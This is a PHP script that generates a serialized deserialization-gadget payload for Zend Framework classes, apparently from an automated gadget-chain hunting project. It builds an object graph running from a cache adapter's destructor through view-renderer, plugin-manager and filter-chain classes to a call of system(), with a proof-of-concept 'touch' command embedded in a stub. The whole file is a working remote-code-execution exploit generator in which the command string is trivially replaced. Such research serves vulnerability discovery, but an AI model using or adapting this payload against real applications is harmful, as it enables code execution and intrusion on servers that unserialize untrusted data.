<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: rce-4
 * chain: Zend\Cache\Storage\Adapter\AbstractAdapter::__destruct (inherited by Memory) → AbstractAdapter::__destruct -> events->detach($handle) -> PhpRenderer::__call -> HelperPluginManager/DecoratorPluginManager::get -> initializers -> FilterChain::__invoke -> FilterChain::filter → exh/tests/rce-4.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-4.php > payload.ser
 */

namespace Zend\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Memory {
    public $data;
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $capabilityMarker;
    public $options;
}
}

namespace Zend\View\Renderer {
#[\AllowDynamicProperties]
class PhpRenderer {
    public $__content;
    public $__renderTrees;
    public $__template;
    public $__templates;
    public $__templateResolver;
    public $__file;
    public $__helpers;
    public $__filterChain;
    public $__vars;
    public $__varsCache;
}
}

namespace Zend\Tag\Cloud {
#[\AllowDynamicProperties]
class DecoratorPluginManager {
    public $aliases;
    public $factories;
    public $instanceOf;
    public $allowOverride;
    public $autoAddInvokableClass;
    public $creationOptions;
    public $serviceLocator;
    public $canonicalNames;
    public $invokableClasses;
    public $abstractFactories;
    public $delegators;
    public $pendingAbstractFactoryRequests;
    public $nestedContextCounter;
    public $nestedContext;
    public $shared;
    public $instances;
    public $initializers;
    public $peeringServiceManagers;
    public $shareByDefault;
    public $retrieveFromPeeringManagerFirst;
    public $throwExceptionInCreate;
    public $canonicalNamesReplacements;
    public $serviceManagerCaller;
}
}

namespace Zend\Filter {
#[\AllowDynamicProperties]
class FilterChain {
    public $filters;
}
}

namespace Zend\Stdlib {
class PriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:2:{i:0;a:2:{s:4:\"data\";a:2:{i:0;O:14:\"Zend\\Json\\Expr\":1:{s:13:\"\x00*\x00expression\";s:64:\"touch '/data/phpggc-hunt/projects/zendframework/exh/proof/rce-4'\";}i:1;s:10:\"__toString\";}s:8:\"priority\";i:3;}i:1;a:2:{s:4:\"data\";s:6:\"system\";s:8:\"priority\";i:2;}}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\Memory'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00data", "\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00capabilityMarker", "\x00*\x00options"];
setp($v1, "data", []);
$v3 = (new \ReflectionClass('Zend\\View\\Renderer\\PhpRenderer'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00Zend\\View\\Renderer\\PhpRenderer\x00__content", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__renderTrees", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__template", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__templates", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__templateResolver", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__file", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__helpers", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__filterChain", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__vars", "\x00Zend\\View\\Renderer\\PhpRenderer\x00__varsCache"];
setp($v3, "__content", "");
setp($v3, "__renderTrees", false);
setp($v3, "__template", null);
setp($v3, "__templates", []);
setp($v3, "__templateResolver", null);
setp($v3, "__file", null);
$v10 = (new \ReflectionClass('Zend\\Tag\\Cloud\\DecoratorPluginManager'))->newInstanceWithoutConstructor();
$v10->__props = ["\x00*\x00aliases", "\x00*\x00factories", "\x00*\x00instanceOf", "\x00*\x00allowOverride", "\x00*\x00autoAddInvokableClass", "\x00*\x00creationOptions", "\x00*\x00serviceLocator", "\x00*\x00canonicalNames", "\x00*\x00invokableClasses", "\x00*\x00abstractFactories", "\x00*\x00delegators", "\x00*\x00pendingAbstractFactoryRequests", "\x00*\x00nestedContextCounter", "\x00*\x00nestedContext", "\x00*\x00shared", "\x00*\x00instances", "\x00*\x00initializers", "\x00*\x00peeringServiceManagers", "\x00*\x00shareByDefault", "\x00*\x00retrieveFromPeeringManagerFirst", "\x00*\x00throwExceptionInCreate", "\x00*\x00canonicalNamesReplacements", "\x00*\x00serviceManagerCaller"];
setp($v10, "aliases", ["htmlcloud" => "Zend\\Tag\\Cloud\\Decorator\\HtmlCloud", "htmlCloud" => "Zend\\Tag\\Cloud\\Decorator\\HtmlCloud", "Htmlcloud" => "Zend\\Tag\\Cloud\\Decorator\\HtmlCloud", "HtmlCloud" => "Zend\\Tag\\Cloud\\Decorator\\HtmlCloud", "htmltag" => "Zend\\Tag\\Cloud\\Decorator\\HtmlTag", "htmlTag" => "Zend\\Tag\\Cloud\\Decorator\\HtmlTag", "Htmltag" => "Zend\\Tag\\Cloud\\Decorator\\HtmlTag", "HtmlTag" => "Zend\\Tag\\Cloud\\Decorator\\HtmlTag", "tag" => "Zend\\Tag\\Cloud\\Decorator\\HtmlTag", "Tag" => "Zend\\Tag\\Cloud\\Decorator\\HtmlTag"]);
setp($v10, "factories", ["Zend\\Tag\\Cloud\\Decorator\\HtmlCloud" => "Zend\\ServiceManager\\Factory\\InvokableFactory", "Zend\\Tag\\Cloud\\Decorator\\HtmlTag" => "Zend\\ServiceManager\\Factory\\InvokableFactory", "zendtagclouddecoratorhtmlcloud" => "Zend\\ServiceManager\\Factory\\InvokableFactory", "zendtagclouddecoratorhtmltag" => "Zend\\ServiceManager\\Factory\\InvokableFactory"]);
setp($v10, "instanceOf", "Zend\\Tag\\Cloud\\Decorator\\DecoratorInterface");
setp($v10, "allowOverride", true);
setp($v10, "autoAddInvokableClass", true);
setp($v10, "creationOptions", null);
setp($v10, "serviceLocator", null);
setp($v10, "canonicalNames", ["detach" => "cname", "cname" => "any"]);
setp($v10, "invokableClasses", ["cname" => "Zend\\Tag\\Cloud\\Decorator\\HtmlCloud"]);
setp($v10, "abstractFactories", []);
setp($v10, "delegators", []);
setp($v10, "pendingAbstractFactoryRequests", []);
setp($v10, "nestedContextCounter", -1);
setp($v10, "nestedContext", []);
setp($v10, "shared", []);
setp($v10, "instances", []);
$v45 = (new \ReflectionClass('Zend\\Filter\\FilterChain'))->newInstanceWithoutConstructor();
$v45->__props = ["\x00*\x00filters"];
$v46 = new \Zend\Stdlib\PriorityQueue(); // Serializable stub, data embedded in class definition
setp($v45, "filters", $v46);
setp($v10, "initializers", [0 => $v45]);
setp($v10, "peeringServiceManagers", []);
setp($v10, "shareByDefault", true);
setp($v10, "retrieveFromPeeringManagerFirst", false);
setp($v10, "throwExceptionInCreate", true);
setp($v10, "canonicalNamesReplacements", ["-" => "", "_" => "", " " => "", "\\" => "", "/" => ""]);
setp($v10, "serviceManagerCaller", null);
setp($v3, "__helpers", $v10);
setp($v3, "__filterChain", null);
setp($v3, "__vars", null);
setp($v3, "__varsCache", []);
setp($v1, "events", $v3);
setp($v1, "eventHandles", [0 => 1]);
setp($v1, "pluginRegistry", null);
setp($v1, "capabilities", null);
setp($v1, "capabilityMarker", null);
setp($v1, "options", null);

echo hunt_ws($v1);
}
